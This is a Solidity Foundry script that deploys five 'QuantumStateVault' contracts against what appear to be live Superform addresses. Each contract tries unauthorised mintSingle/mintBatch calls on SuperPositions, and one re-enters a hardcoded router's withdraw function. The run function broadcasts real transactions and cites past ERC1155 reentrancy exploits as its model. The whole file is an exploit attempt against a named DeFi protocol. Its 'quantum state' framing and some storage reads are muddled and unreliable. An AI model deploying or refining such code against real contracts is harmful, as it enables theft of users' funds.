// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function mintBatch(
        address srcSender_,
        address dstSender_,
        uint256[] memory ids_,
        uint256[] memory amounts_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function balanceOfBatch(address[] memory accounts, uint256[] memory ids) external view returns (uint256[] memory);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title MultiConfigQuantumStateTest
 * @notice Tests quantum state exploitation in multiple configurations
 * Based on ERC1155 reentrancy exploits (Revest Finance, Siren Market)
 */
contract QuantumStateVault_Config1 {
    // Config 1: Direct mint, immediate read, STATICCALL observation
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    uint256 public quantumBalance = 0;
    bool public quantumDetected = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    function withdraw(uint256 amount) external returns (uint256) {
        // Attempt mint
        try ISuperPositions(superPositions).mintSingle(owner, owner, SUPERFORM_ID, amount) {
            // Success - read immediately
            quantumBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            quantumDetected = true;
        } catch {
            // Failed - but read state during failure
            quantumBalance = this.readBalance_STATICCALL();
            if (quantumBalance > 0) quantumDetected = true;
        }
        return amount;
    }
    
    function readBalance_STATICCALL() external view returns (uint256) {
        bytes memory callData = abi.encodeWithSelector(
            ISuperPositions.balanceOf.selector,
            owner,
            SUPERFORM_ID
        );
        (bool success, bytes memory returnData) = superPositions.staticcall(callData);
        if (success && returnData.length >= 32) {
            return abi.decode(returnData, (uint256));
        }
        return 0;
    }
    
    receive() external payable {}
}

contract QuantumStateVault_Config2 {
    // Config 2: Batch mint, multiple reads, storage observation
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    uint256 public quantumBalance = 0;
    uint256 public storageBalance = 0;
    bool public quantumDetected = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    function withdraw(uint256 amount) external returns (uint256) {
        uint256[] memory ids = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = SUPERFORM_ID;
        amounts[0] = amount;
        
        // Attempt batch mint
        try ISuperPositions(superPositions).mintBatch(owner, owner, ids, amounts) {
            quantumBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            storageBalance = this.readStorageDirect();
            if (quantumBalance > 0 || storageBalance > 0) quantumDetected = true;
        } catch {
            // Read both view and storage
            quantumBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            storageBalance = this.readStorageDirect();
            if (quantumBalance > 0 || storageBalance > 0) quantumDetected = true;
        }
        return amount;
    }
    
    function readStorageDirect() external view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(owner, SUPERFORM_ID));
        uint256 value;
        assembly {
            value := sload(slot)
        }
        return value;
    }
    
    receive() external payable {}
}

contract QuantumStateVault_Config3 {
    // Config 3: Mint with callback, reentrancy during mint
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    IRouter public router;
    uint256 public quantumBalance = 0;
    bool public reentered = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
        router = IRouter(0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a);
    }
    
    function withdraw(uint256 amount) external returns (uint256) {
        // Attempt mint
        try ISuperPositions(superPositions).mintSingle(owner, owner, SUPERFORM_ID, amount) {
            // Success - read and reenter
            quantumBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            if (quantumBalance > 0 && !reentered) {
                reentered = true;
                // Reenter withdrawal with quantum balance
                this.reenterWithdrawal(amount);
            }
        } catch {
            // Failed - but check state
            quantumBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        }
        return amount;
    }
    
    function reenterWithdrawal(uint256 amount) external {
        bytes memory data = "";
        router.singleDirectMultiVaultWithdraw(data);
    }
    
    receive() external payable {}
}

contract QuantumStateVault_Config4 {
    // Config 4: Multiple mint attempts, state persistence check
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    uint256 public attempt1Balance = 0;
    uint256 public attempt2Balance = 0;
    uint256 public attempt3Balance = 0;
    bool public statePersisted = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    function withdraw(uint256 amount) external returns (uint256) {
        // Attempt 1
        try ISuperPositions(superPositions).mintSingle(owner, owner, SUPERFORM_ID, amount) {
            attempt1Balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        } catch {
            attempt1Balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        }
        
        // Attempt 2
        try ISuperPositions(superPositions).mintSingle(owner, owner, SUPERFORM_ID, amount) {
            attempt2Balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        } catch {
            attempt2Balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        }
        
        // Attempt 3
        try ISuperPositions(superPositions).mintSingle(owner, owner, SUPERFORM_ID, amount) {
            attempt3Balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        } catch {
            attempt3Balance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        }
        
        // Check if state persisted across attempts
        if (attempt1Balance > 0 || attempt2Balance > 0 || attempt3Balance > 0) {
            statePersisted = true;
        }
        
        return amount;
    }
    
    receive() external payable {}
}

contract QuantumStateVault_Config5 {
    // Config 5: Low-level call mint, assembly observation
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    uint256 public quantumBalance = 0;
    uint256 public assemblyBalance = 0;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    function withdraw(uint256 amount) external returns (uint256) {
        // Low-level call to mint
        bytes memory mintData = abi.encodeWithSelector(
            ISuperPositions.mintSingle.selector,
            owner,
            owner,
            SUPERFORM_ID,
            amount
        );
        
        (bool success, ) = superPositions.call(mintData);
        
        // Read via view
        quantumBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        
        // Read via assembly
        assemblyBalance = this.readBalanceAssembly();
        
        return amount;
    }
    
    function readBalanceAssembly() external view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(owner, SUPERFORM_ID));
        uint256 value;
        assembly {
            value := sload(slot)
        }
        return value;
    }
    
    receive() external payable {}
}

contract MockRouter {
    address public vault;
    
    constructor(address _vault) {
        vault = _vault;
    }
    
    function triggerWithdrawal(uint256 amount) external {
        (bool success, ) = vault.call(abi.encodeWithSignature("withdraw(uint256)", amount));
        if (!success) {
            // Try with different signature
            (success, ) = vault.call(abi.encodeWithSelector(bytes4(keccak256("withdraw(uint256)")), amount));
        }
    }
}

contract TestMultiConfigQuantumState is Script {
    function run() external {
        console.log("=== Testing Multiple Quantum State Configurations ===");
        console.log("Based on ERC1155 reentrancy exploits (Revest, Siren)");
        
        vm.startBroadcast();
        
        // Test Config 1: Direct mint, STATICCALL
        console.log("\n=== Config 1: Direct Mint + STATICCALL ===");
        QuantumStateVault_Config1 vault1 = new QuantumStateVault_Config1();
        console.log("Vault 1:", address(vault1));
        MockRouter router1 = new MockRouter(address(vault1));
        router1.triggerWithdrawal(1 ether);
        console.log("Quantum detected:", vault1.quantumDetected() ? 1 : 0);
        console.log("Quantum balance:", vault1.quantumBalance());
        
        // Test Config 2: Batch mint, storage read
        console.log("\n=== Config 2: Batch Mint + Storage Read ===");
        QuantumStateVault_Config2 vault2 = new QuantumStateVault_Config2();
        console.log("Vault 2:", address(vault2));
        MockRouter router2 = new MockRouter(address(vault2));
        router2.triggerWithdrawal(1 ether);
        console.log("Quantum detected:", vault2.quantumDetected() ? 1 : 0);
        console.log("View balance:", vault2.quantumBalance());
        console.log("Storage balance:", vault2.storageBalance());
        
        // Test Config 3: Mint with reentrancy
        console.log("\n=== Config 3: Mint + Reentrancy ===");
        QuantumStateVault_Config3 vault3 = new QuantumStateVault_Config3();
        console.log("Vault 3:", address(vault3));
        MockRouter router3 = new MockRouter(address(vault3));
        router3.triggerWithdrawal(1 ether);
        console.log("Quantum balance:", vault3.quantumBalance());
        console.log("Reentered:", vault3.reentered() ? 1 : 0);
        
        // Test Config 4: Multiple attempts
        console.log("\n=== Config 4: Multiple Mint Attempts ===");
        QuantumStateVault_Config4 vault4 = new QuantumStateVault_Config4();
        console.log("Vault 4:", address(vault4));
        MockRouter router4 = new MockRouter(address(vault4));
        router4.triggerWithdrawal(1 ether);
        console.log("Attempt 1 balance:", vault4.attempt1Balance());
        console.log("Attempt 2 balance:", vault4.attempt2Balance());
        console.log("Attempt 3 balance:", vault4.attempt3Balance());
        console.log("State persisted:", vault4.statePersisted() ? 1 : 0);
        
        // Test Config 5: Low-level call, assembly
        console.log("\n=== Config 5: Low-Level Call + Assembly ===");
        QuantumStateVault_Config5 vault5 = new QuantumStateVault_Config5();
        console.log("Vault 5:", address(vault5));
        MockRouter router5 = new MockRouter(address(vault5));
        router5.triggerWithdrawal(1 ether);
        console.log("View balance:", vault5.quantumBalance());
        console.log("Assembly balance:", vault5.assemblyBalance());
        
        console.log("\n=== All Configurations Tested ===");
        
        vm.stopBroadcast();
    }
}






